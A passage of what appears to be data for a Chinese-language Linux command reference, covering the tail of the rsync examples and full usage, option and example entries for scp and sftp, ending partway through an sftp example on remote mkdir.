`deleting obsolete.tmp` 就是预演告诉你会被删除的文件，`main.c` 是会被传输的文件。此时磁盘并未真正改变，确认这个删除列表可接受后再去掉 -n 执行。

**用 --delete 做严格镜像**

--delete 让目标端与源端完全一致，源端没有的文件会被删掉。

```bash
rsync -avz --delete /data/www/ alice@backup:/data/www/
```

警告：--delete 是破坏性操作，一旦源路径写错或源端数据不完整，目标端文件会被不可逆地删除。永远先用 -n --delete 预演；对重要数据可以配合 --backup --backup-dir=/backup 把被删文件先备份下来。

**理解尾斜杠带来的目录结构差异**

源路径末尾有没有斜杠，决定了复制的是目录内容还是目录本身。

```bash
rsync -av src/ dest/    # 把 src 里的内容放到 dest 下面
rsync -av src  dest/    # 在 dest 下面创建 src 目录，再把内容放进去
```

第一条执行后 dest 下直接是 src 里的文件；第二条执行后是 dest/src/文件。做备份时两者选出的结构不同，恢复路径也随之不同，务必按需要选择。目标路径的尾斜杠一般不改变语义，但保持书写一致可以减少误解。

**排除不需要同步的文件**

用 --exclude 按模式过滤，可以多次指定，支持通配符。

```bash
rsync -avz --exclude=\u0027*.log\u0027 --exclude=\u0027tmp/\u0027 project/ alice@host:/home/alice/project/
```

输出（节选）：

```
sending incremental file list
./
main.c
README.md
```

所有 .log 文件和 tmp 目录及其内容都被跳过。若只是想排除 git 仓库的元数据，可以写 --exclude=\u0027.git/\u0027；排除规则较多时改用 --exclude-from=文件 更清晰。

**用 include 覆盖 exclude 精确控制**

规则按顺序匹配、先匹配者生效，所以 include 要写在 exclude 前面。

```bash
rsync -avz --include=\u0027*/\u0027 --include=\u0027*.conf\u0027 --exclude=\u0027*\u0027 /etc/app/ alice@host:/backup/app/
```

这里先 include 所有目录以允许递归进入，再 include 所有 .conf 文件，最后用 --exclude=\u0027*\u0027 排除其余一切。如果顺序写反，--exclude=\u0027*\u0027 会先把所有东西排除掉，include 就永远不会有匹配机会。

**保留硬链接、ACL 和扩展属性**

-a 不包含 -H、-A、-X，完整备份时要单独加上。

```bash
rsync -aHAXz source/ alice@host:/backup/source/
```

-H 保留硬链接关系，-A 保留 ACL 并隐含保留权限，-X 保留扩展属性如 SELinux 标签。这些选项要求两端文件系统和服务端配置都支持相应特性，否则可能被忽略或报错；普通文件同步通常不需要，用在系统级备份中才常见。

**限速同步避免占满带宽**

用 --bwlimit 限制传输速率，单位是 KB/s。

```bash
rsync -avz --bwlimit=1024 bigfile.iso alice@host:/data/
```

这里把速率限制在约 1 MB/s，适合在业务高峰期为其他服务让路。配合 --progress 可以看到速率确实被压在限制附近。

**用 --checksum 精确判断文件差异**

当两端文件大小和修改时间碰巧相同但内容不同时，用 -c 改用校验和判断。

```bash
rsync -avzc project/ alice@host:/home/alice/project/
```

-c 会让两端读取整个文件计算校验和，对大文件和大目录会显著增加磁盘 I/O，只在确实怀疑时间戳不可信时使用。它改变的是"是否需要传输"的判断方式，与 rsync 传输完成后自动做的完整性校验是两回事。

**断点续传保留部分传输文件**

用 -P 同时获得部分文件保留和进度显示，适合传输容易中断的大文件。

```bash
rsync -avz -P large-dump.sql alice@host:/data/
```

输出（节选）：

```
large-dump.sql
     45,891,072  45%   12.30MB/s    0:01:42

sent 45,895,116 bytes  received 31 bytes  12.29Mbytes/sec
```

中途按 Ctrl+C 中断后，目标端会保留已传的部分文件而不是删除它；下次执行同样的命令，rsync 会从断点继续，而不是从头再传。若想中断后完全重传，不要用 -P 或 --partial。

**指定非默认 SSH 端口进行远程同步**

用 -e 给 ssh 传端口参数，远程同步即可走自定义端口。

```bash
rsync -avz -e \u0027ssh -p 2222\u0027 project/ alice@192.168.1.10:/home/alice/project/
```

-e 后面的命令要用引号包住，这样 -p 2222 作为参数传给 ssh 而不是被 rsync 解释。若配置了 ~/.ssh/config 别名，也可以直接 rsync -avz project/ alias:/path/ 而省去 -e。

**同步到 rsync 守护进程模块**

目标用双冒号加模块名时，rsync 直接连守护进程而不是走 ssh。

```bash
rsync -avz /data/www/ alice@backup.example.com::www/
```

双冒号形式对应服务端配置的模块，可访问的路径和权限由服务端 rsyncd.conf 决定，默认端口 873，需要时用 --port 修改。若守护进程设了密码，可用 --password-file 指定密码文件以实现免交互。

**只同步更新过的文件**

用 -u 保护目标端较新的文件不被旧版本覆盖，用 --existing 只更新已有文件。

```bash
rsync -avzu project/ alice@host:/home/alice/project/
rsync -avz --existing newfiles/ alice@host:/home/alice/project/
```

第一条中目标端比源端新的文件会被跳过；第二条只更新目标端已经存在的文件，不会创建新文件。两者都适合双向编辑后谨慎回写的场景。

**列出远程文件而不传输**

只给一个源参数时 rsync 默认列出文件，也可用 --list-only 明确表示。

```bash
rsync --list-only alice@host:/var/log/
```

输出：

```
drwxr-xr-x          4,096 2026/11/22 10:30:12 .
-rw-r--r--        142,000 2026/11/21 23:59:01 access.log
-rw-r--r--         38,120 2026/11/22 09:15:44 error.log
```

每行依次是权限、大小、修改时间和文件名。这可以在真正同步前先确认远端有哪些文件，避免误操作。

**备份被 --delete 删除的文件**

用 --backup 加 --backup-dir 把即将被删或覆盖的文件存到单独目录。

```bash
rsync -avz --delete --backup --backup-dir=/backup/2026-11-22 --suffix=.bak \\
    /data/www/ alice@host:/data/www/
```

目标端被删的文件会以 .bak 后缀移到 /backup/2026-11-22 下，按日期分目录保留便于回滚。这是给 --delete 加的一道安全网，重要数据同步建议采用。

**输出详细统计便于核对**

用 --stats 查看传输的文件数和字节数，适合写入日志做审计。

```bash
rsync -avz --stats project/ alice@host:/home/alice/project/
```

输出（节选）：

```
Number of files: 4 (reg: 3, dir: 1)
Number of created files: 0
Total file size: 17,940 bytes
Total transferred file size: 15,940 bytes
Literal data: 15,940 bytes
Matched data: 0 bytes
```

这里 Total file size 是同步范围内文件的总大小，Total transferred file size 是实际传输的文件数据大小，Matched data 表示通过增量算法在本地匹配上、无需传输的部分。若增量生效，Matched data 会明显大于零。''',
  ),
  LinuxCommand(
    name: 'scp',
    category: CategoryId.network,
    function: '在网络上的主机之间安全地复制文件',
    basicUsage: '''```bash
scp [选项] 源... 目标
```

scp 用来在本机和远程主机之间复制文件，它跑在 SSH 连接之上，复用 SSH 的认证方式和加密通道，所以传输过程中的数据和口令都不会以明文出现在网络上。只要你能用 ssh 登录某台机器，通常也就能用 scp 往它传文件或从它取文件。它工作时会在需要的时候提示输入口令或密钥口令，这一点和 ssh 登录完全一致。

最核心的语法是 `user@host:路径` 这种写法，冒号前面是远程主机的用户名和主机名，冒号后面是远程主机上的路径。用户名可以省略，此时使用本地当前用户名；路径也可以省略，此时指远程用户的家目录。源和目标都可以是本地路径或这种远程写法，于是就产生了三种典型用法：本地传到远程、远程取到本地、以及远程传到远程。本地路径如果要避免被误认成主机，可以写成绝对路径或用 `./` 开头，这样即使文件名里带冒号也不会出错。

另一个容易踩坑的地方是端口选项必须写成大写 -P，因为小写 -p 已经被保留用来保留文件属性，写成小写会让命令变成完全不同的含义。源和目标越具体越好：远程路径省略时默认落到用户家目录，本地路径用绝对路径或 ./ 开头可以消除歧义，这样即便文件名里含冒号也不会被误认成主机。

默认情况下 scp 会显示一个进度条，逐行列正在进行的文件、完成百分比、已传字节数、传输速率和预计剩余时间，传完一个文件进度条会被下一行覆盖。整个传输是加密的，速度会比明文协议略慢，但可以加 -C 打开压缩来改善慢速链路上的表现。如果两端主机都是远程机器，数据默认在两台远程主机之间直连传输，加 -3 则改为经过本机中转，这在两台远程主机之间无法直接认证时很有用。

使用中有几个细节值得留意。远程路径中的通配符由远程 shell 展开，所以含空格或特殊字符的文件名要小心加引号，尤其是配合旧的 SCP 协议时。从远程下载文件时，scp 默认会检查收到的文件名是否和请求的一致，防止远端送来意料之外的文件；若因不同系统的通配符解释差异导致误判，可以用 -T 关掉这项检查，但前提是信任服务端。传输中断后默认会删除未传完的临时文件，想保留断点可以用前面提到的相关做法配合断点续传工具。''',
    options: '''- `-3`：让两台远程主机之间的复制经过本机中转。默认情况下远程到远程的复制是两端直连的，需要源端能直接认证到目标端；加上 -3 后数据先传到本机再由本机送出，适合两端互相不可达或无法直接认证的场景。注意在使用旧 SCP 协议（通过 -O 指定）时，这个选项会让第二台主机进入批处理模式，因为 scp 无法同时向两台主机询问口令。

- `-4`：强制只使用 IPv4 地址进行解析和连接。当主机同时有 IPv4 和 IPv6 地址而你希望走 IPv4 时用，例如 scp -4 file user@host:/tmp。

- `-6`：强制只使用 IPv6 地址进行解析和连接，仅在双方都支持 IPv6 时可用，例如 scp -6 file user@host:/tmp。

- `-A`：允许把本地的 ssh-agent 认证代理转发到远程系统，默认不转发。转发出去后可以在远程继续用本地 agent 里的密钥访问其他主机，但这是一项有安全风险的选项，能访问远程 agent socket 的人可能冒用本地身份，除非确有必要不要开启。

- `-B`：选择批处理模式，阻止 scp 询问口令或密钥口令。适合在脚本里使用，此时必须事先配好免密认证，否则认证失败会直接退出而不是卡在提示上。

- `-C`：启用压缩，相当于把 -C 传给底层的 ssh。对文本、日志等可压缩的大文件在慢速链路上能明显提速，对已经压缩过的图片、压缩包则几乎没有收益，还会额外消耗 CPU。

- `-c cipher`：指定加密传输所使用的加密算法，这个选项直接传给 ssh。当两端对算法有特定要求（例如合规策略只允许某几种算法）时用，例如 scp -c aes256-ctr file user@host:/tmp。

- `-D sftp_server_path`：直接连接本地的 SFTP 服务程序，而不是通过 ssh 连接远端的服务。主要用于调试客户端和服务端，普通日常传输不会用到。

- `-F ssh_config`：指定一个替代的用户级 SSH 配置文件，直接传给 ssh。当你要用一份临时的、不同于 ~/.ssh/config 的配置来连接时用。

- `-i identity_file`：指定用于公钥认证的私钥文件，直接传给 ssh。密钥不在默认的 ~/.ssh 目录、或者要针对某台主机使用特定密钥时用它，例如 scp -i ~/.ssh/id_ed25519 file user@host:/tmp。

- `-J destination`：先连接到指定的跳板机，再从跳板机建立到最终目标的 TCP 转发，是 ProxyJump 配置指令的命令行快捷方式。多个跳板机用逗号分隔，例如 scp -J jump host 这类写法在目标机器只能经堡垒机访问时非常常见。

- `-l limit`：限制使用的带宽，单位是 Kbit/s（千比特每秒）。例如 scp -l 1000 file user@host:/tmp 把速率限制在约 1 Mbit/s。注意这里限制的是带宽而非字节数，换算字节要除以八。

- `-O`：强制使用旧的 SCP 协议而不是 SFTP 协议进行传输。OpenSSH 9.0 之后 scp 默认走 SFTP，如果对面服务端没有实现 SFTP，或者某些通配符、波浪号路径的兼容行为需要旧协议，才用这个选项；旧协议要求远端 shell 参与通配符匹配，对引号的处理要格外小心。

- `-o ssh_option`：按 ssh_config 配置文件的格式向 ssh 传递选项，用于没有单独命令行开关的配置项，例如 scp -o StrictHostKeyChecking=no 或 scp -o ConnectTimeout=10。可传递的项目非常多，包括 BatchMode、Port、IdentitiesOnly、ProxyCommand、ServerAliveInterval 等，完整清单见 ssh_config。

- `-P port`：指定连接远程主机的端口。必须写成大写 P，因为小写 -p 已被保留用于保留文件属性；这点与 ssh 用小写 -p 指端口相反。远程 sshd 改过端口时务必加上，例如 scp -P 2222 file user@host:/tmp。

- `-p`：保留源文件的修改时间、访问时间和权限位。做备份或镜像时希望目标端文件和源端属性一致就加它，例如 scp -p report.pdf user@host:/backup。

- `-q`：静默模式，关闭进度条，并抑制 ssh 的警告和诊断信息。适合写在脚本里让输出干净；但出错时的提示也会变少，排查问题时不要使用。

- `-R`：让两台远程主机之间的复制通过在源端主机上执行 scp 来完成。这要求源端主机上的 scp 能够无需口令地认证到目标端，和 -3 的经本机中转是不同的路径选择。

- `-r`：递归复制整个目录树。注意 scp 在遍历目录时会跟随符号链接，也就是说符号链接指向的内容会被当作普通文件复制，而不是保留链接本身，这和 rsync 的默认行为不同。

- `-S program`：指定用于加密连接的程序名，该程序必须理解 ssh 的选项。只有在你想用别的 SSH 实现来承载连接时才需要它。

- `-T`：关闭严格的文件名检查。默认情况下从远程复制到本地目录时，scp 会核对收到的文件名是否与命令行请求的一致，以防服务端送来意外文件；当不同系统的 shell 对通配符解释有差异、导致想要的文件被拒绝时，可以用它关闭检查，代价是完全信任服务端。

- `-v`：详细模式，让 scp 和 ssh 打印进度相关的调试信息。排查连接、认证和配置问题时很有用；多个 -v 还能提高详细程度。

- `-X sftp_option`：指定控制 SFTP 协议行为的选项。可用的子选项有 nrequests=value（控制同时进行的读写请求数量，默认 64 个）和 buffer=value（控制单次读写的缓冲区大小，默认 32KB），例如 scp -X buffer=65536 file user@host:/tmp，用于针对高延迟链路做性能调优。''',
    examples: '''**把本地文件复制到远程主机并观察进度**

最典型的上传用法，把文件送到远程用户的家目录。默认会显示进度条，每行对应一个文件。

```bash
scp report.pdf alice@192.168.1.10:
```

输出：

```
report.pdf            100%  1420KB   1.4MB/s   00:01
```

各字段的含义依次是：report.pdf 是正在传输的文件名；100% 表示该文件已传输完成；1420KB 是已传输的数据量，进度条在传输过程中会随字节数增长；1.4MB/s 是当前的平均传输速率；00:01 是预计剩余时间（ETA），这里是 1 秒。传输多个文件时，每传完一个就换行显示下一个，已完成的进度行会被终端刷新覆盖，最终只留下最后一次刷新的画面。熟悉 cp 的人会很快上手：命令结构几乎一样，只是远程路径要写成 user@host:路径，-r 递归、-p 保留属性这些参数含义也相通，主要区别是多了主机语法和大写的端口选项 -P。

**从远程主机下载文件到本地**

把源和目标换一下位置即可下载，冒号左边是远程，右边是本地路径。这里把远程家目录下的日志取到当前目录。

```bash
scp alice@192.168.1.10:app.log ./app.log
```

输出：

```
app.log               100%   876KB   876.0KB/s   00:01
```

若省略本地目标文件名，例如 scp alice@192.168.1.10:app.log .，文件会以原名保存在当前目录。

**使用非默认 SSH 端口**

远程 sshd 监听在 2222 端口时，必须用大写 -P 指定，写成小写 -p 会变成保留文件属性的意思，导致连接仍走 22 端口而失败。

```bash
scp -P 2222 report.pdf alice@192.168.1.10:/tmp/
```

传输成功后没有任何输出，因为进度条在完成后被清掉；要确认结果可以登录远端用 ls 查看。

**递归复制整个目录**

用 -r 把本地目录连同里面的子目录和文件一起送过去，目标目录若不存在会被创建。

```bash
scp -r project/ alice@192.168.1.10:/home/alice/
```

输出（每个文件一行）：

```
project/main.c          100%   2048      2.0KB/s   00:00
project/README.md       100%   532       0.5KB/s   00:00
project/src/util.c      100%  15360      15.0KB/s   00:01
```

注意 scp 会跟随符号链接，链接指向的内容会被复制成普通文件而不是链接本身；这一点与 rsync 默认保留符号链接的行为不同，复制含链接的目录树时要心里有数。

**保留文件的时间戳和权限**

备份场景下加 -p，让目标端文件保留源端的修改时间、访问时间和权限位。

```bash
scp -p database.sql alice@192.168.1.10:/backup/
```

输出：

```
database.sql          100%  51200KB  25.6MB/s   00:02
```

不加 -p 时，目标文件的时间戳是传输完成的当前时间，权限也按远端默认规则生成。

**用指定私钥进行认证**

密钥不在默认位置、或者某台主机需要专用密钥时，用 -i 指向私钥文件。

```bash
scp -i ~/.ssh/id_ed25519 report.pdf alice@192.168.1.10:/tmp/
```

如果私钥设置了口令，scp 会提示输入密钥口令；如果认证失败且服务端拒绝密码登录，会报 Permission denied (publickey)，此时应检查密钥路径和权限（私钥文件权限通常要求 600）。

**静默模式下传输**

在脚本里不希望看到进度条和 ssh 的提示信息时用 -q。

```bash
scp -q daily.csv alice@192.168.1.10:/data/
```

这条命令正常情况下不输出任何内容，靠退出码判断是否成功：0 表示成功，非 0 表示失败。由于错误信息也被抑制，调试脚本时建议先去掉 -q 跑一遍。

**限制传输带宽**

用 -l 限制占用的带宽，单位是 Kbit/s。这里把速率限制在大约 1 Mbit/s，避免占满公司的上行链路。

```bash
scp -l 1000 backup.tar.gz alice@192.168.1.10:/backup/
```

输出：

```
backup.tar.gz         100%  20480KB  128.0KB/s   02:40
```

这里速率约 128KB/s，正好是 1000 Kbit/s 除以 8 的理论值，预计剩余时间也随之变长（2 分 40 秒）。限速适合在业务高峰期为 scp 让路。

**在慢速链路上启用压缩**

传输未压缩的文本、日志、CSV 时，-C 能明显减少实际传输的数据量。

```bash
scp -C access.log alice@192.168.1.10:/logs/
```

输出：

```
access.log            100%  10240KB   5.1MB/s   00:02
```

注意 -C 对本身已经压缩过的 .zip、.jpg 等文件几乎无效，只会白白消耗两端 CPU。

**指定加密算法**

合规策略要求使用特定算法时，用 -c 传给底层 ssh。

```bash
scp -c aes256-ctr report.pdf alice@192.168.1.10:/tmp/
```

若服务端不支持该算法，会报 no matching cipher found，此时需要改用双方都支持的算法，例如 aes128-ctr 或 chacha20-poly1305@openssh.com。

**用详细模式排查连接问题**

连不上或认证失败时用 -v 看 ssh 在每一步做了什么，多个 -v 更详细。

```bash
scp -v report.pdf alice@192.168.1.10:/tmp/
```

输出片段（节选）：

```
debug1: Connecting to 192.168.1.10 [192.168.1.10] port 22.
debug1: Connection established.
debug1: Authentications that can continue: publickey,password
debug1: Offering public key: /home/alice/.ssh/id_ed25519
debug1: Authentication succeeded (publickey).
report.pdf            100%  1420KB   1.4MB/s   00:01
```

逐行含义：第一行显示解析出的目标 IP 和连接端口；第二行表示 TCP 连接已建立；第三行列出了服务端接受的认证方式；第四行显示客户端尝试用某个公钥认证；第五行说明认证成功。若卡在认证阶段，就重点看 Offering public key 和 Authentications that can continue 附近的信息。

**两台远程主机之间直接复制**

源和目标都是远程写法时，数据默认在两台远程主机之间直连，无需经过本机。

```bash
scp alice@host1:/data/file.txt bob@host2:/data/
```

这要求 host1 上的 scp 能免密登录 host2，否则会提示输入 host2 的口令，或者因无法交互认证而失败。

**让远程到远程的复制经过本机中转**

两台远程主机无法互相认证时，加 -3 让数据绕经本机。

```bash
scp -3 alice@host1:/data/file.txt bob@host2:/data/
```

此时两端都只需和本机建立连接，本机同时扮演下载和上传的角色；代价是传输速度受本机带宽和磁盘中转影响，大文件会明显变慢。

**通过跳板机复制到内网主机**

目标主机只能经堡垒机访问时，用 -J 指定跳板机，scp 会先连跳板再转发到目标。

```bash
scp -J jump.example.com report.pdf alice@10.0.0.5:/tmp/
```

跳板机需要允许 TCP 转发；多个跳板可以用逗号分隔，例如 -J jump1,jump2。这等价于在配置里写 ProxyJump，能省去手工先登跳板再传文件的麻烦。

**用 scp URI 格式并指定端口**

除了 user@host:路径，还可以用 scp:// 的 URI 写法，端口直接写在主机后面。

```bash
scp report.pdf scp://alice@192.168.1.10:2222//home/alice/
```

注意 URI 里主机后面的双斜杠表示绝对路径起点，写成 scp://alice@host/tmp 则指相对用户家目录的 tmp。使用 URI 格式时，-R 选项下目标端不能再单独指定端口。

**强制使用 IPv4 或 IPv6**

主机同时有两类地址而你想明确选其一，用 -4 或 -6。

```bash
scp -4 report.pdf alice@example.com:/tmp/
scp -6 report.pdf alice@example.com:/tmp/
```

如果链路不通，IPv6 失败时默认可能不会自动退回 IPv4，此时显式指定 -4 往往能解决问题；反之亦然。

**一次复制多个文件和通配符匹配**

scp 的源可以是多个文件，远程通配符由远端 shell 展开，注意引号的使用。

```bash
scp \u0027*.log\u0027 alice@192.168.1.10:/logs/
```

这里的单引号让通配符作为字面量交给远端展开，匹配的是远程家目录下的 .log 文件；如果写成不含引号的本地 *.log，则会先由本地 shell 展开成当前目录的日志文件。由于不同系统 shell 对通配符的解释差异可能导致收到的文件名与请求不符，若遇到意外拒绝可用 -T 关闭严格检查，但前提是信任服务端。''',
  ),
  LinuxCommand(
    name: 'sftp',
    category: CategoryId.network,
    function: '基于 SSH 的安全交互式文件传输',
    basicUsage: '''```bash
sftp [选项] [user@host[:路径]]
sftp [选项] -b 批处理文件 [user@host]
```

sftp 是一个运行在 SSH 连接之上的文件传输程序，所有命令和数据都经过加密通道传送，因此即便在不安全的网络里使用也不会泄露口令或文件内容。它提供的是一个交互式会话：连上远程主机后出现 `sftp>` 提示符，你在这个提示符后输入命令，就像操作一个迷你的文件管理 shell。命令分两类，一类作用于远程主机，例如 ls、cd、get、put、mkdir、rm；另一类作用于本地主机，通常以 l 开头，例如 lcd、lls、lmkdir。用 pwd 看远程当前目录，用 lpwd 看本地当前目录，这是分辨自己站在哪一边的常用办法。

最简单的用法是 sftp 后跟 user@host，回车后按提示输入口令即进入交互界面。也可以把远程路径直接写在主机名后面，例如 sftp alice@host:/var/log，登录后远程当前目录就是 /var/log，省去再 cd 一次。会话里输入 help 或 ? 可以列出全部可用命令，输入 bye 或 quit 结束会话并退出，输入 exit 也是一样的效果。

由于底层就是 SSH，认证和加密都由 SSH 负责，会话里的口令、命令和文件内容都受到保护。命令体系里既有作用于远端的 ls、cd、get、put、mkdir、rm，也有以 l 开头的本地侧命令，还有基于 SSH 的端口、密钥和跳板机选项；因为没有独立的数据连接，也不存在主动模式、被动模式这类需要设置的概念。

除了交互式使用，sftp 还支持 -b 批处理模式，把一串命令写在文件里让它自动执行，配合密钥认证就能放进 cron 做定时同步，无需人工输入口令。批处理模式下一旦某条关键命令失败，sftp 会立即中止，适合对结果要求严格的自动化场景。传输过程中默认显示进度条，包含文件名、百分比、已传字节数、速率和预计剩余时间，想关掉可以用 -q。

使用中要注意几点。递归传输目录时用 get -r 或 put -r，sftp 在递归遍历时不会跟随符号链接，链接会被保留为链接而不是复制其指向的内容。远程文件名含空格或通配符时要恰当加引号。连接端口不是 22 时要用大写 -P 指定，不要误写成小写。认证方式既可以是口令也可以是公钥，生产环境推荐用密钥并禁用密码登录，以避免口令被暴力破解。''',
    options: '''- `-4`：强制只使用 IPv4 地址进行解析和连接，例如 sftp -4 alice@host。当主机同时有 IPv4 和 IPv6 地址而你希望走 IPv4 时用。

- `-6`：强制只使用 IPv6 地址进行解析和连接，仅在双方都支持 IPv6 时可用，例如 sftp -6 alice@host。

- `-A`：允许把本地 ssh-agent 认证代理转发到远程系统，默认不转发。转发后可以在远程会话里继续使用本地 agent 中的密钥访问其他主机，但能访问远程 agent socket 的人也可能冒用这些身份，除非确有必要不要开启。

- `-a`：尝试续传已中断的传输，而不是覆盖已有的部分文件或完整文件。注意如果本地已有的部分内容与源文件不一致，续传后的结果文件可能损坏，所以只对确实中断的同名文件使用它。

- `-B buffer_size`：指定文件传输使用的缓冲区大小，单位是字节，默认 32768。缓冲区越大往返次数越少，在高延迟链路上可能更快，但内存占用也更高，例如 sftp -B 65536 alice@host。

- `-b batchfile`：批处理模式，从指定的文件读取命令而不是从标准输入读取，用 - 表示从标准输入读。适合与非交互的密钥认证配合做自动化；若 get、put、rename、rm、mkdir、ls 等命令失败，sftp 会中止。命令前加 - 可以抑制失败导致的中止，加 @ 可以抑制命令回显。

- `-C`：启用压缩，通过给 ssh 传 -C 实现。传输文本、日志等可压缩文件时能减少数据量，对已压缩的二进制文件收益很小。

- `-c cipher`：选择加密数据传输所用的算法，直接传给 ssh。用于满足特定的合规或兼容要求，例如 sftp -c aes256-ctr alice@host。

- `-D sftp_server_command`：直接连接本地的 SFTP 服务程序，而不是通过 ssh 连接远端的服务，命令可以带参数。主要用于调试客户端和服务端，日常传输不用。

- `-F ssh_config`：指定替代的用户级 SSH 配置文件，直接传给 ssh。当你要用一份临时配置连接目标时使用。

- `-f`：请求文件传输完成后立即把数据刷新写入磁盘。上传时只有在服务端实现了 fsync@openssh.com 扩展时才会生效，对确保数据真正落盘有帮助，但会稍微拖慢速度。

- `-i identity_file`：指定用于公钥认证的私钥文件，直接传给 ssh。密钥不在默认位置时使用，例如 sftp -i ~/.ssh/id_ed25519 alice@host。

- `-J destination`：先连接指定的跳板机，再从跳板机建立到最终目标的 TCP 转发，是 ProxyJump 配置指令的快捷方式，多个跳板机用逗号分隔。目标主机只能经堡垒机访问时非常有用。

- `-l limit`：限制使用的带宽，单位是 Kbit/s，例如 sftp -l 1000 alice@host 把速率限制在约 1 Mbit/s。换算成字节要除以八，适合避免传输占满链路。

- `-N`：禁用静默模式，例如覆盖由 -b 批处理模式隐含的静默设置。当你既想批处理又想看到进度和提示时用。

- `-o ssh_option`：按 ssh_config 配置文件的格式向 ssh 传递选项，用于没有独立 sftp 开关的配置项，例如 sftp -oPort=24 -o ConnectTimeout=10 alice@host。ConnectTimeout 控制连接超时，StrictHostKeyChecking 控制主机密钥校验策略，都是常见用途。

- `-P port`：指定连接远程主机的端口。必须写成大写 P，因为小写 -p 已被保留用于保留文件时间、访问时间和权限。远程 sshd 改过端口时务必加上，例如 sftp -P 2222 alice@host。

- `-p`：保留被传输文件的修改时间、访问时间和权限模式。做镜像或备份时希望两端属性一致就加它。

- `-q`：静默模式，关闭进度条，并抑制 ssh 的警告和诊断信息。适合脚本中让输出干净，但出错时的提示也会变少。

- `-R num_requests`：指定任意时刻允许同时未完成的请求数量，默认 64。适当增大可以在高延迟链路上略微提升传输速度，代价是内存占用增加，例如 sftp -R 128 alice@host。

- `-r`：递归复制整个目录，作用于上传和下载两个方向。注意 sftp 在递归遍历时不会跟随符号链接，链接会被保留为链接而不是复制其指向的内容。

- `-S program`：指定用于加密连接的程序名，该程序必须理解 ssh 的选项。只有在要用别的 SSH 实现承载连接时才需要。

- `-s subsystem | sftp_server`：指定远程主机上的 SSH2 子系统名称或 SFTP 服务程序路径。当远端 sshd 没有配置默认的 sftp 子系统时，用它显式指定服务端入口。

- `-v`：提高日志级别，并把这个选项也传给 ssh。连接或认证出问题时用它观察详细过程，多个 -v 更详细。

- `-X sftp_option`：指定控制 SFTP 协议行为的选项。可用子选项有 nrequests=value（同时进行的读写请求数，默认 64）和 buffer=value（单次读写缓冲区大小，默认 32KB），例如 sftp -X nrequests=128 alice@host。''',
    examples: '''**连接远程主机并进入交互式会话**

直接用用户名和主机名连接，按提示输入口令后进入 sftp> 提示符，随后就可以输入交互命令。

```bash
sftp alice@192.168.1.10
```

输出：

```
alice@192.168.1.10\u0027s password:
Connected to 192.168.1.10.
sftp>
```

逐行含义：第一行是口令提示，输入时屏幕不会回显字符；第二行表示 SSH 连接和认证都已成功；第三行的 sftp> 是交互提示符，等待你输入命令。若主机密钥首次连接未被信任，还会先出现 The authenticity of host ... can\u0027t be established 的确认提示，输入 yes 并回车后才会继续到口令环节。输入 bye 或 quit 即可结束会话。从 ftp 转过来的人会注意到两点不同：这里不需要设置主动或被动模式，因为所有数据都走 SSH 连接，明文口令和抓包风险也随之消失；get、put、ls、cd 这些命令虽然名字相似，但还多出 lcd、lls 这类专门操作本地一侧的命令，认证则直接复用 SSH 的用户名和密钥。

**使用非默认端口连接**

远程 sshd 监听在 2222 端口时用大写 -P 指定，和 ssh 的小写 -p 不同。

```bash
sftp -P 2222 alice@192.168.1.10
```

输出：

```
alice@192.168.1.10\u0027s password:
Connected to 192.168.1.10.
sftp>
```

若端口写错或服务端未监听，会报 Connection refused 而不是出现口令提示，这是判断端口是否正确的最直接线索。

**用指定私钥连接**

密钥不在默认位置、或某台主机需要专用密钥时用 -i 指定。

```bash
sftp -i ~/.ssh/id_ed25519 alice@192.168.1.10
```

进入会话后若认证成功会直接出现 sftp> 提示符，不显示口令提示；若密钥口令已设置则会提示输入密钥口令。若报 Permission denied (publickey)，先检查密钥文件路径和权限（私钥一般为 600）。

**浏览远程目录并查看文件列表**

进入会话后用 pwd、ls、cd 查看和切换远程目录，ls -l 还能看到详细属性。

```bash
sftp alice@192.168.1.10
sftp> pwd
Remote working directory: /home/alice
sftp> ls -l
-rw-r--r--    1 alice    alice       1420 Nov 22 10:30 report.pdf
drwxr-xr-x    2 alice    alice       4096 Nov 22 09:12 data
sftp> cd data
sftp> pwd
Remote working directory: /home/alice/data
```

ls -l 的输出字段依次是：文件类型与权限（-rw-r--r-- 表示普通文件可读写，d 开头表示目录）、硬链接数、所有者、所属组、字节大小、修改日期时间和文件名。cd data 把远程当前目录切到 data 子目录，之后 get、put 等命令都以它为基准。

**查看和切换本地目录**

带 l 前缀的命令作用于本地一侧，ls 作用于远程一侧，二者不要混淆。

```bash
sftp> lpwd
Local working directory: /home/bob
sftp> lls
Downloads   notes.txt   upload
sftp> lcd Downloads
sftp> lpwd
Local working directory: /home/bob/Downloads
```

lpwd 显示本地当前目录，lls 列出本地文件，lcd 切换本地目录。这组命令在下载时决定了文件落到本地哪里、上传时决定了从本地哪里取文件，是最容易搞错的地方。

**从远程下载文件**

在 sftp> 提示符下用 get 下载，文件名省略时保持原名。

```bash
sftp> get report.pdf
Fetching /home/alice/report.pdf to report.pdf
/home/alice/report.pdf   100%  1420KB   1.4MB/s   00:01
```

第一行说明正在把远程的 /home/alice/report.pdf 取到本地的 report.pdf；第二行是进度条，依次是远程完整路径、完成百分比、已传字节数、传输速率和预计剩余时间。想另起本地文件名可以在 get 后跟第二个参数，例如 get report.pdf report.bak。若远程路径含空格要用引号包住。

**把本地文件上传到远程**

用 put 上传，用法与 get 对称，第一个参数是本地文件，第二个可选的参数是远程目标名。

```bash
sftp> put notes.txt /home/alice/uploads/notes.txt
Uploading notes.txt to /home/alice/uploads/notes.txt
notes.txt                100%   820KB   820.0KB/s   00:01
```

第一行说明上传的源和目标；第二行进度条里的文件名是本地文件名，后面字段含义同上。远程目标目录必须已经存在，否则会报 No such file or directory，可以先 mkdir 建好目录。

**递归下载或上传整个目录**

在交互会话里给 get 或 put 加 -r 即可递归传输目录。

```bash
sftp> get -r data
Fetching /home/alice/data/ to data
sftp> put -r upload
Uploading upload/ to /home/alice/upload
```

注意 sftp 在递归遍历目录时不会跟随符号链接，符号链接会被保留为链接而不是复制其指向的文件内容，这一点与 scp 的 -r 不同。目标端的父目录需要事先存在。

**批量下载多个文件并控制提示**

mget 支持通配符批量下载，prompt 命令决定每个文件是否逐个询问确认，off 可关闭提示。

```bash
sftp> prompt off
sftp> mget *.log
Fetching /home/alice/access.log to access.log
Fetching /home/alice/error.log to error.log
```

prompt off 关闭逐个确认，适合无人值守批量下载；prompt on 则恢复确认。上传侧的对应命令是 mput，用法类似。注意通配符由 sftp 在远程展开，和本地 shell 的展开规则不同。

**在远程创建、删除和重命名文件**

mkdir 建目录，rm 删文件，rmdir 删空目录，rename 改名或移动，这些命令直接作用于远程主机。

```bash
sftp> mkdir backups
